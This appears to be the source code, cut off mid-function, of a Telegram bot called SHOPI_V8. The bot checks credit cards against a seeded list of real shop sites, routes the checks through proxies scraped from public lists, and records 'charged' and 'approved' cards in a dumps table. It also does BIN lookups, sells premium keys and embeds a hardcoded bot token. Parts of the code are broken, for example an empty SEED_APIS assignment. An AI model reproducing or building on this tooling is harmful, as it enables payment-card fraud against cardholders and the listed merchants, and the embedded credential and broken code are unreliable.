#!/usr/bin/env python3
"""
SHOPI_V8 — CC Checker + Auto Proxy Harvester + Dump Forwarder
Owner : @zyeleo  |  Chan: @zyeleos
"""
import asyncio, io, itertools, logging, os, random, re, sqlite3, sys
import string, threading, time
from datetime import datetime, timezone, timedelta
from html import escape as _html_escape
from logging.handlers import RotatingFileHandler

import aiohttp
import telebot
from telebot import types

# ── config ─────────────────────────────────────────────────────
BOT_TOKEN  = os.environ.get("BOT_TOKEN", "9156185360:AAGOBPahhi6ZF60zqkqBDoYxhDak4vJ-1CQ")
ADMIN_IDS  = [int(x) for x in os.environ.get("ADMIN_IDS", "6566026385").split(",") if x.strip().isdigit()]
BOT_NAME   = "SHOPI_V8"
OWNER_TG   = "@zyeleo"
OWNER_CHAN = "@zyeleos"

API_TIMEOUT         = 25
MAX_THREADS         = 10
BULK_CHUNK          = 10_000
ERROR_RETRY_COUNT   = 3
ERROR_RETRY_DELAY   = 0.6
HEALTH_INTERVAL     = 180
EDIT_THROTTLE       = 2.5
IST                 = timezone(timedelta(hours=5, minutes=30))

API_PARK_THRESHOLD = 3
API_COOLDOWN_SECS  = 45
API_REVIVE_BURST   = 5
NO_API_BACKOFF     = 2.0

# ── proxy harvester config ─────────────────────────────────────
HARVEST_INTERVAL    = 900      # 15 min between cycles
HARVEST_FETCH_CONC  = 30
HARVEST_TEST_CONC   = 300
HARVEST_TIMEOUT     = 6
HARVEST_RECHECK_N   = 5        # re-test old proxies every N cycles
PROXY_CHECK_URL     = "http://checkip.amazonaws.com"
PROXY_CHECK_URL_TLS = "https://checkip.amazonaws.com"

HARVEST_SOURCES = [
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",   "http"),
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",   "http"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",   "http"),
    ("https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks4/data.txt", "socks4"),
    ("https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks5/data.txt", "socks5"),
    ("https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/http.txt",   "http"),
    ("https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",   "http"),
    ("https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/iplocate/free-proxy-list/main/protocols/http.txt", "http"),
    ("https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/http.txt",   "http"),
    ("https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",   "http"),
    ("https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks4_proxies.txt", "socks4"),
    ("https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks5_proxies.txt", "socks5"),
    ("https://raw.githubusercontent.com/vmheaven/VMHeaven-Free-Proxy-Updated/main/http.txt",   "http"),
    ("https://raw.githubusercontent.com/vmheaven/VMHeaven-Free-Proxy-Updated/main/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/vmheaven/VMHeaven-Free-Proxy-Updated/main/socks5.txt", "socks5"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all",   "http"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=10000&country=all", "socks4"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all", "socks5"),
    ("https://www.proxy-list.download/api/v1/get?type=http",   "http"),
    ("https://www.proxy-list.download/api/v1/get?type=socks4", "socks4"),
    ("https://www.proxy-list.download/api/v1/get?type=socks5", "socks5"),
    ("https://openproxylist.xyz/http.txt",   "http"),
    ("https://openproxylist.xyz/socks4.txt", "socks4"),
    ("https://openproxylist.xyz/socks5.txt", "socks5"),
    ("https://proxyspace.pro/http.txt",   "http"),
    ("https://proxyspace.pro/socks4.txt", "socks4"),
    ("https://proxyspace.pro/socks5.txt", "socks5"),
    ("https://spys.me/proxy.txt", "http"),
    ("https://spys.me/socks.txt", "socks5"),
    ("https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt", "socks5"),
    ("https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt", "http"),
]

# ── static seeds ───────────────────────────────────────────────
WELCOME_KEY_PLAN, WELCOME_KEY_DAYS, WELCOME_KEY_MAX_U = "premium", 1, 1
F_SITES, F_APIS, F_PROXY = "sites.json", "api.json", "proxy.json"
PAGE_SIZE = 8
BC_PROGRESS_EVERY = 25
BC_SLEEP = 0.05

SEED_APIS = 
SEED_SITES = ["https://bookshelfthomasville.com", "https://cboystv.com",
              "https://askunclejack.com", "https://clumpies.com",
              "https://ipibooks.com", "https://just-t.com", "https://momoslimes.com"]

# ── logging ────────────────────────────────────────────────────
log = logging.getLogger("shopi"); log.setLevel(logging.INFO)
_fmt = logging.Formatter("%(asctime)s [%(levelname)s] [%(threadName)s] %(message)s")
_h = logging.StreamHandler(sys.stdout); _h.setFormatter(_fmt); log.addHandler(_h)
try:
    _fh = RotatingFileHandler("shopi.log", maxBytes=5_000_000, backupCount=3, encoding="utf-8")
    _fh.setFormatter(_fmt); log.addHandler(_fh)
except Exception: pass
log.propagate = False

# ── file helpers ───────────────────────────────────────────────
_flocks = {F_SITES: threading.Lock(), F_APIS: threading.Lock(), F_PROXY: threading.Lock()}

def _read_lines(p):
    try:
        if not os.path.exists(p): return []
        with open(p, "r", encoding="utf-8") as f: return [l.strip() for l in f if l.strip()]
    except Exception: return []

def _write_lines(p, lines):
    try:
        tmp = p + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in lines: f.write(l + "\n")
        os.replace(tmp, p)
    except Exception as e: log.warning(f"write {p}: {e}")

def _append_line(p, line):
    line = (line or "").strip()
    if not line: return False
    with _flocks[p]:
        ex = _read_lines(p)
        if line in ex: return False
        ex.append(line); _write_lines(p, ex); return True

def _remove_line(p, line):
    with _flocks[p]:
        ex = _read_lines(p)
        if line not in ex: return False
        _write_lines(p, [x for x in ex if x != line]); return True

def _seed():
    if not _read_lines(F_SITES): _write_lines(F_SITES, SEED_SITES)
    if not _read_lines(F_APIS):  _write_lines(F_APIS,  SEED_APIS)
_seed()

# ── styling ────────────────────────────────────────────────────
SMALL_CAPS = str.maketrans({
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ',
})
def to_styled(t): return _html_escape(t.translate(SMALL_CAPS))

class Btn(types.InlineKeyboardButton):
    def __init__(self, *a, style="", **k):
        super().__init__(*a, **k)
        if style: self._style = style
    def to_dict(self):
        d = super().to_dict()
        if getattr(self, "_style", ""): d["style"] = self._style
        return d

D1 = "━━━━━━━━━━━━━━━━━━━━"; D2 = "────────────────────"
def panel(title, body, footer=""):
    L = [f"<blockquote><b>{D1}", f"⚡ {title}", f"{D1}", body]
    if footer: L += [D2, footer]
    L.append(f"{D1}</b></blockquote>")
    return "\n".join(L)

def ist_now(): return datetime.now(IST).strftime("%I:%M:%S %p IST")
def ist_elapsed(ts):
    try:
        s = max(0, int(time.time()) - int(ts or 0))
        return f"{s//3600:02d}:{(s%3600)//60:02d}:{s%60:02d}"
    except Exception: return "00:00:00"

# ── db ─────────────────────────────────────────────────────────
DB = "shopii_v8.db"; _dbl = threading.Lock()
def dbc():
    c = sqlite3.connect(DB, check_same_thread=False, timeout=30)
    c.row_factory = sqlite3.Row
    c.execute("PRAGMA journal_mode=WAL"); c.execute("PRAGMA synchronous=NORMAL")
    c.execute("PRAGMA busy_timeout=5000")
    return c

def db_init():
    with dbc() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (uid INTEGER PRIMARY KEY, username TEXT,
            plan TEXT DEFAULT 'free', expires INTEGER DEFAULT 0, created INTEGER DEFAULT 0);
        CREATE TABLE IF NOT EXISTS keys (key TEXT PRIMARY KEY, plan TEXT, days INTEGER,
            max_users INTEGER, used INTEGER DEFAULT 0, created_by INTEGER, created INTEGER);
        CREATE TABLE IF NOT EXISTS key_redeems (key TEXT, uid INTEGER, ts INTEGER,
            PRIMARY KEY(key, uid));
        CREATE TABLE IF NOT EXISTS sessions (uid INTEGER PRIMARY KEY,
            checked INTEGER DEFAULT 0, approved INTEGER DEFAULT 0,
            charged INTEGER DEFAULT 0, threeds INTEGER DEFAULT 0,
            dead INTEGER DEFAULT 0, errors INTEGER DEFAULT 0,
            start_ts INTEGER DEFAULT 0, active INTEGER DEFAULT 0,
            msg_id INTEGER DEFAULT 0, chat_id INTEGER DEFAULT 0);
        CREATE TABLE IF NOT EXISTS bin_cache (b6 TEXT PRIMARY KEY, info TEXT, ts INTEGER);

        CREATE TABLE IF NOT EXISTS proxies (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ip TEXT NOT NULL, port INTEGER NOT NULL,
            type TEXT NOT NULL DEFAULT 'http',
            latency INTEGER DEFAULT 0,
            source TEXT DEFAULT 'auto',
            last_checked INTEGER DEFAULT 0,
            added_by INTEGER DEFAULT 0,
            added_at INTEGER DEFAULT 0,
            UNIQUE(ip, port, type)
        );
        CREATE INDEX IF NOT EXISTS idx_proxies_lat ON proxies(latency);

        CREATE TABLE IF NOT EXISTS user_proxies (
            uid INTEGER NOT NULL,
            ip TEXT NOT NULL, port INTEGER NOT NULL,
            type TEXT NOT NULL DEFAULT 'http',
            added_at INTEGER NOT NULL,
            PRIMARY KEY(uid, ip, port, type)
        );

        CREATE TABLE IF NOT EXISTS dumps (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            uid INTEGER NOT NULL, username TEXT,
            kind TEXT NOT NULL,
            card TEXT NOT NULL,
            site TEXT, price TEXT, response TEXT,
            ts INTEGER NOT NULL
        );
        CREATE INDEX IF NOT EXISTS idx_dumps_uid ON dumps(uid);
        CREATE INDEX IF NOT EXISTS idx_dumps_kind ON dumps(kind);
        """)
db_init()

# migrate legacy proxy.json into proxies table
try:
    _legacy = _read_lines(F_PROXY)
    if _legacy:
        with _dbl, dbc() as c:
            for raw in _legacy:
                p = normalise_proxy(raw) if 'normalise_proxy' in globals() else raw
                m = re.match(r"^(?:([a-z]+)://)?(?:[^@]*@)?([\d.]+):(\d+)$", raw)
                if m:
                    t = m.group(1) or 'http'
                    c.execute("INSERT OR IGNORE INTO proxies(ip,port,type,latency,source,last_checked,added_at) "
                              "VALUES(?,?,?,?,?,?,?)",
                              (m.group(2), int(m.group(3)), t, 0, 'manual', 0, int(time.time())))
            c.commit()
except Exception: pass

# ── db helpers ─────────────────────────────────────────────────
def db_upsert_user(uid, u):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT INTO users(uid,username,created) VALUES(?,?,?) "
                      "ON CONFLICT(uid) DO UPDATE SET username=excluded.username",
                      (uid, u or str(uid), int(time.time())))
    except Exception: pass

def db_get_user(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_set_plan(uid, plan, days):
    try:
        with _dbl, dbc() as c:
            exp = int(time.time()) + days * 86400 if days > 0 else 0
            c.execute("UPDATE users SET plan=?,expires=? WHERE uid=?", (plan, exp, uid))
    except Exception: pass

def db_is_premium(uid):
    try:
        if uid in ADMIN_IDS: return True
        u = db_get_user(uid)
        if not u: return False
        return u["plan"] in ("premium", "admin") and (u["expires"] == 0 or u["expires"] > int(time.time()))
    except Exception: return False

def db_plan_label(uid):
    try:
        if uid in ADMIN_IDS: return "👑 Aᴅᴍɪɴ"
        u = db_get_user(uid)
        if u and u["plan"] in ("premium", "admin") and (u["expires"] == 0 or u["expires"] > int(time.time())):
            return "💎 Pʀᴇᴍɪᴜᴍ"
    except Exception: pass
    return "🆓 Fʀᴇᴇ"

def db_save_key(k, plan, days, mx, uid):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (k, plan, days, mx, uid, int(time.time())))
    except Exception: pass

def db_redeem_key(key, uid):
    try:
        with _dbl, dbc() as c:
            row = c.execute("SELECT * FROM keys WHERE key=?", (key,)).fetchone()
            if not row: return None, "invalid"
            if c.execute("SELECT 1 FROM key_redeems WHERE key=? AND uid=?", (key, uid)).fetchone():
                return None, "already"
            used = c.execute("SELECT COUNT(*) FROM key_redeems WHERE key=?", (key,)).fetchone()[0]
            if used >= row["max_users"]: return None, "used"
            c.execute("INSERT INTO key_redeems(key,uid,ts) VALUES(?,?,?)", (key, uid, int(time.time())))
            c.execute("UPDATE keys SET used=used+1 WHERE key=?", (key,))
            return dict(row), "ok"
    except Exception: return None, "error"

def db_gen_welcome_key(uid):
    try:
        with _dbl, dbc() as c:
            if c.execute("SELECT 1 FROM key_redeems WHERE uid=?", (uid,)).fetchone(): return None
            k = f"SOLO-{''.join(random.choices(string.ascii_uppercase+string.digits, k=8))}-1D-1U"
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (k, "premium", 1, 1, 0, int(time.time())))
            return k
    except Exception: return None

def db_session_init(uid, cid, mid):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO sessions(uid,checked,approved,charged,threeds,dead,errors,
                         start_ts,active,msg_id,chat_id) VALUES(?,0,0,0,0,0,0,?,1,?,?)
                         ON CONFLICT(uid) DO UPDATE SET checked=0,approved=0,charged=0,threeds=0,
                         dead=0,errors=0,start_ts=excluded.start_ts,active=1,
                         msg_id=excluded.msg_id,chat_id=excluded.chat_id""",
                      (uid, int(time.time()), mid, cid))
    except Exception: pass

def db_session_tick(uid, f):
    try:
        with _dbl, dbc() as c:
            c.execute(f"UPDATE sessions SET {f}={f}+1,checked=checked+1 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_close(uid):
    try:
        with _dbl, dbc() as c: c.execute("UPDATE sessions SET active=0 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_get(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM sessions WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_stats():
    try:
        with dbc() as c:
            tu = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            tp = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?",
                           (int(time.time()),)).fetchone()[0]
            tk = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        return tu, tp, tk
    except Exception: return 0, 0, 0

def db_all_uids():
    try:
        with dbc() as c: return [r["uid"] for r in c.execute("SELECT uid FROM users")]
    except Exception: return []

def db_bin_get(b6):
    try:
        with dbc() as c:
            r = c.execute("SELECT info,ts FROM bin_cache WHERE b6=?", (b6,)).fetchone()
            if r and (time.time() - r["ts"]) < 86400 * 7: return r["info"]
    except Exception: pass
    return None

def db_bin_set(b6, info):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT OR REPLACE INTO bin_cache(b6,info,ts) VALUES(?,?,?)",
                      (b6, info, int(time.time())))
    except Exception: pass

# ── proxy DB helpers ───────────────────────────────────────────
def db_proxy_stats():
    try:
        with dbc() as c:
            total = c.execute("SELECT COUNT(*) FROM proxies").fetchone()[0]
            live  = c.execute("SELECT COUNT(*) FROM proxies WHERE latency>0").fetchone()[0]
            auto  = c.execute("SELECT COUNT(*) FROM proxies WHERE source='auto' AND latency>0").fetchone()[0]
            manual= c.execute("SELECT COUNT(*) FROM proxies WHERE source='manual'").fetchone()[0]
            avg   = c.execute("SELECT AVG(latency) FROM proxies WHERE latency>0").fetchone()[0]
            users = c.execute("SELECT COUNT(DISTINCT uid) FROM user_proxies").fetchone()[0]
        return {"total": total, "live": live, "auto": auto, "manual": manual,
                "avg": int(avg) if avg else 0, "user_providers": users}
    except Exception:
        return {"total":0,"live":0,"auto":0,"manual":0,"avg":0,"user_providers":0}

def db_live_proxy_count():
    try:
        with dbc() as c:
            return c.execute("SELECT COUNT(*) FROM proxies WHERE latency>0").fetchone()[0]
    except Exception: return 0

def db_list_live_proxies(limit=50):
    try:
        with dbc() as c:
            rows = c.execute("SELECT ip,port,type,latency,source FROM proxies "
                             "WHERE latency>0 ORDER BY latency ASC LIMIT ?", (limit,)).fetchall()
        return [dict(r) for r in rows]
    except Exception: return []

def db_add_proxy(ip, port, type_, latency, source, added_by=0):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO proxies(ip,port,type,latency,source,last_checked,added_by,added_at)
                         VALUES(?,?,?,?,?,?,?,?)
                         ON CONFLICT(ip,port,type) DO UPDATE SET
                            latency=excluded.latency,
                            last_checked=excluded.last_checked,
                            source=excluded.source""",
                      (ip, port, type_, latency, source, int(time.time()), added_by, int(time.time())))
    except Exception: pass

def db_delete_proxy_by_id(pid):
    try:
        with _dbl, dbc() as c: c.execute("DELETE FROM proxies WHERE id=?", (pid,))
    except Exception: pass

def db_clear_proxies(where=""):
    try:
        with _dbl, dbc() as c:
            c.execute(f"DELETE FROM proxies {where}".strip())
    except Exception: pass

def db_pick_auto_proxy():
    try:
        with dbc() as c:
            r = c.execute("SELECT ip,port,type FROM proxies WHERE latency>0 "
                          "ORDER BY RANDOM() LIMIT 1").fetchone()
        if not r: return ""
        scheme = "http" if r["type"] == "https" else r["type"]
        return f"{scheme}://{r['ip']}:{r['port']}"
    except Exception: return ""

def db_get_user_proxy(uid):
    try:
        with dbc() as c:
            r = c.execute("SELECT ip,port,type FROM user_proxies WHERE uid=? "
                          "ORDER BY added_at DESC LIMIT 1", (uid,)).fetchone()
        return dict(r) if r else None
    except Exception: return None

def db_set_user_proxy(uid, ip, port, type_):
    try:
        with _dbl, dbc() as c:
            c.execute("DELETE FROM user_proxies WHERE uid=?", (uid,))
            c.execute("INSERT INTO user_proxies(uid,ip,port,type,added_at) VALUES(?,?,?,?,?)",
                      (uid, ip, port, type_, int(time.time())))
    except Exception: pass

def db_remove_user_proxy(uid):
    try:
        with _dbl, dbc() as c: c.execute("DELETE FROM user_proxies WHERE uid=?", (uid,))
    except Exception: pass

def db_pick_user_proxy(uid):
    r = db_get_user_proxy(uid)
    if not r: return ""
    scheme = "http" if r["type"] == "https" else r["type"]
    return f"{scheme}://{r['ip']}:{r['port']}"

def db_log_dump(uid, uname, kind, card, site, price, response):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT INTO dumps(uid,username,kind,card,site,price,response,ts) "
                      "VALUES(?,?,?,?,?,?,?,?)",
                      (uid, uname, kind, card, site or "", price or "", response or "", int(time.time())))
    except Exception: pass

def db_user_dumps(uid, limit=50):
    try:
        with dbc() as c:
            return [dict(r) for r in c.execute(
                "SELECT * FROM dumps WHERE uid=? ORDER BY id DESC LIMIT ?", (uid, limit))]
    except Exception: return []

def db_all_dumps(limit=100):
    try:
        with dbc() as c:
            return [dict(r) for r in c.execute("SELECT * FROM dumps ORDER BY id DESC LIMIT ?", (limit,))]
    except Exception: return []

# ── runtime state ──────────────────────────────────────────────
_api_lock = threading.Lock(); _site_lock = threading.Lock()
_api_cycle = None; _site_cycle = None
_bulk_active, _bulk_stop, _user_state = {}, {}, {}
_api_alive, _api_fails, _api_parked_at = {}, {}, {}
_edit_lock = {}
_admin_state = {}
_admin_page  = {}
_broadcast_stop = {}
_broadcast_prog = {}
_harvest_lock = threading.Lock()
_harvest_state = {"running": False, "scraped": 0, "tested": 0, "alive": 0,
                  "cycle": 0, "last_ts": 0, "enabled": True, "last_msg": ""}

def _refresh_api():
    global _api_cycle
    now = time.time()
    with _api_lock:
        all_urls = _read_lines(F_APIS); live = []
        for u in all_urls:
            if _api_alive.get(u, True): live.append(u); continue
            if now - _api_parked_at.get(u, 0) >= API_COOLDOWN_SECS:
                _api_alive[u] = True; _api_fails[u] = 0; live.append(u)
        if not live and all_urls:
            for u in all_urls[:API_REVIVE_BURST]:
                _api_alive[u] = True; _api_fails[u] = 0; live.append(u)
        _api_cycle = itertools.cycle(live) if live else None

def _next_api():
    with _api_lock:
        if _api_cycle is None: _refresh_api()
        try: return next(_api_cycle) if _api_cycle else ""
        except StopIteration: return ""

def _park_api(api, reason=""):
    if not api: return
    _api_fails[api] = _api_fails.get(api, 0) + 1
    if _api_fails[api] >= API_PARK_THRESHOLD and _api_alive.get(api, True):
        _api_alive[api] = False; _api_parked_at[api] = time.time()
        log.warning(f"[api] park {api} ({_api_fails[api]}x) {reason}")
        _refresh_api()

def _refresh_site():
    global _site_cycle
    with _site_lock:
        urls = _read_lines(F_SITES)
        _site_cycle = itertools.cycle(urls) if urls else None

def _next_site():
    with _site_lock:
        if _site_cycle is None: _refresh_site()
        try: return next(_site_cycle) if _site_cycle else ""
        except StopIteration: return ""

for u in _read_lines(F_APIS):
    _api_alive.setdefault(u, True); _api_fails.setdefault(u, 0); _api_parked_at.setdefault(u, 0)
_refresh_api(); _refresh_site()

# ── proxy testing ──────────────────────────────────────────────
def normalise_proxy(raw):
    raw = (raw or "").strip()
    if not raw: return ""
    if re.match(r"^[a-z]+://", raw, re.I): return raw
    if "@" in raw: return "http://" + raw
    parts = raw.split(":")
    if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 2: return "http://" + raw
    return raw

_IP_PORT_RE = re.compile(r"\b((?:\d{1,3}\.){3}\d{1,3})\s*[:\s]\s*(\d{1,5})\b")

def _valid_ip(ip):
    try:
        p = ip.split(".")
        return len(p) == 4 and all(0 <= int(x) <= 255 and str(int(x)) == x for x in p)
    except Exception:
        return False

def _extract_ip_ports(text):
    out = []
    for m in _IP_PORT_RE.finditer(text):
        ip, port = m.group(1), int(m.group(2))
        if _valid_ip(ip) and 0 < port < 65536:
            out.append((ip, port))
    return out

async def _test_proxy_async(session, ip, port, type_, timeout=HARVEST_TIMEOUT):
    scheme = "http" if type_ == "https" else type_
    url = f"{scheme}://{ip}:{port}"
    t0 = time.perf_counter()
    try:
        async with session.get(PROXY_CHECK_URL, proxy=url,
                               timeout=aiohttp.ClientTimeout(total=timeout),
                               ssl=False) as r:
            if r.status == 200:
                await r.read()
                return int((time.perf_counter() - t0) * 1000)
    except Exception:
        pass
    t0 = time.perf_counter()
    try:
        async with session.get(PROXY_CHECK_URL_TLS, proxy=url,
                               timeout=aiohttp.ClientTimeout(total=timeout),
                               ssl=False) as r:
            if r.status == 200:
                await r.read()
                return int((time.perf_counter() - t0) * 1000)
    except Exception:
        pass
    return None

def _test_proxy_sync(pxy_url, timeout=HARVEST_TIMEOUT):
    """Test a single proxy URL synchronously (used from FSM handlers)."""
    return asyncio.run(_test_proxy_async_url(pxy_url, timeout))

async def _test_proxy_async_url(pxy_url, timeout):
    t0 = time.perf_counter()
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(PROXY_CHECK_URL, proxy=pxy_url,
                             timeout=aiohttp.ClientTimeout(total=timeout), ssl=False) as r:
                if r.status == 200:
                    await r.read()
                    return int((time.perf_counter() - t0) * 1000)
    except Exception:
        pass
    return None

# ── harvester ──────────────────────────────────────────────────
async def _harvest_once():
    if not _harvest_state["enabled"]: return
    if _harvest_state["running"]: return
    _harvest_state["running"] = True
    _harvest_state["cycle"] += 1
    _harvest_state["scraped"] = 0
    _harvest_state["tested"] = 0
    _harvest_state["alive"] = 0

    try:
        found = {}
        connector = aiohttp.TCPConnector(limit=HARVEST_FETCH_CONC * 2, ssl=False)
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s:
            sem = asyncio.Semaphore(HARVEST_FETCH_CONC)
            async def fetch(url, type_):
                async with sem:
                    try:
                        async with s.get(url) as r:
                            if r.status != 200: return
                            txt = await r.text(errors="ignore")
                            for ip, port in _extract_ip_ports(txt):
                                found[(ip, port, type_)] = True
                    except Exception: pass
            await asyncio.gather(*[fetch(u, t) for u, t in HARVEST_SOURCES])
        _harvest_state["scraped"] = len(found)
        log.info(f"[harvest] scraped {len(found)} unique")

        # filter existing
        with dbc() as c:
            existing = {(r["ip"], r["port"], r["type"])
                        for r in c.execute("SELECT ip, port, type FROM proxies")}
        new = [k for k in found if k not in existing]
        _harvest_state["tested"] = len(new)
        log.info(f"[harvest] {len(new)} new to test")

        # test
        alive = []
        if new:
            connector = aiohttp.TCPConnector(limit=HARVEST_TEST_CONC * 2, ssl=False)
            timeout = aiohttp.ClientTimeout(total=HARVEST_TIMEOUT + 2)
            async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s:
                sem = asyncio.Semaphore(HARVEST_TEST_CONC)
                async def test(ip, port, type_):
                    async with sem:
                        lat = await _test_proxy_async(s, ip, port, type_)
                        if lat is not None:
                            alive.append((ip, port, type_, lat))
                await asyncio.gather(*[test(ip, port, t) for ip, port, t in new])

        _harvest_state["alive"] = len(alive)
        log.info(f"[harvest] {len(alive)} alive")

        # save
        with _dbl, dbc() as c:
            for ip, port, type_, lat in alive:
                try:
                    c.execute("""INSERT INTO proxies(ip,port,type,latency,source,last_checked,added_at)
                                 VALUES(?,?,?,?,?,?,?)
                                 ON CONFLICT(ip,port,type) DO UPDATE SET
                                    latency=excluded.latency,
                                    last_checked=excluded.last_checked,
                                    source=excluded.source""",
                              (ip, port, type_, lat, 'auto', int(time.time()), int(time.time())))
                except Exception: pass
            c.commit()

        # periodic recheck
        if _harvest_state["cycle"] % HARVEST_RECHECK_N == 0:
            await _recheck_old_proxies()

        _harvest_state["last_ts"] = int(time.time())
        _harvest_state["last_msg"] = f"cycle {_harvest_state['cycle']}: +{len(alive)} live"
    except Exception as e:
        log.error(f"[harvest] error: {e}")
        _harvest_state["last_msg"] = f"error: {e}"
    finally:
        _harvest_state["running"] = False

async def _recheck_old_proxies():
    with dbc() as c:
        rows = [dict(r) for r in c.execute("SELECT id, ip, port, type FROM proxies")]
    if not rows: return
    log.info(f"[harvest] rechecking {len(rows)} old proxies")
    connector = aiohttp.TCPConnector(limit=HARVEST_TEST_CONC * 2, ssl=False)
    timeout = aiohttp.ClientTimeout(total=HARVEST_TIMEOUT + 2)
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s:
        sem = asyncio.Semaphore(HARVEST_TEST_CONC)
        results = []
        async def test(r):
            async with sem:
                lat = await _test_proxy_async(s, r["ip"], r["port"], r["type"])
                results.append((r["id"], lat))
        await asyncio.gather(*[test(r) for r in rows])

    to_del, to_upd = [], []
    for pid, lat in results:
        if lat is None: to_del.append((pid,))
        else: to_upd.append((lat, int(time.time()), pid))
    with _dbl, dbc() as c:
        if to_del: c.executemany("DELETE FROM proxies WHERE id=?", to_del); c.commit()
        if to_upd: c.executemany("UPDATE proxies SET latency=?,last_checked=? WHERE id=?", to_upd); c.commit()
    log.info(f"[harvest] recheck: {len(to_upd)} alive, {len(to_del)} dead")

def _harvest_loop():
    time.sleep(10)  # let bot start
    while True:
        try:
            asyncio.run(_harvest_once())
        except Exception as e:
            log.error(f"[harvest-loop] {e}")
        time.sleep(HARVEST_INTERVAL)

# ── bin ────────────────────────────────────────────────────────
def _extract_b6(t):
    if not t: return ""
    t = t.strip()
    cand = re.split(r"[|\s:/]+", t)[0].strip()
    if cand.isdigit() and 6 <= len(cand) <= 19: return cand[:6]
    m = re.search(r"\d{6,19}", t)
    return m.group(0)[:6] if m else ""

async def _lookup_bin(b6):
    b6 = (b6 or "")[:6]
    if not b6.isdigit() or len(b6) < 6: return "Invalid BIN"
    cached = db_bin_get(b6)
    if cached: return cached
    for u in (f"https://lookup.binlist.net/{b6}", f"https://bins.antipublic.cc/bins/{b6}"):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                async with s.get(u, headers={"Accept-Version": "3", "User-Agent": "Mozilla/5.0"}) as r:
                    if r.status != 200: continue
                    d = await r.json(content_type=None)
                    if not d: continue
                    scheme = (d.get("scheme") or d.get("brand") or "").upper()
                    bank = (d.get("bank") or {}).get("name", "") if isinstance(d.get("bank"), dict) else (d.get("bank", "") or "")
                    country = (d.get("country") or {}).get("name", "") if isinstance(d.get("country"), dict) else (d.get("country", "") or "")
                    emoji = (d.get("country") or {}).get("emoji", "") if isinstance(d.get("country"), dict) else ""
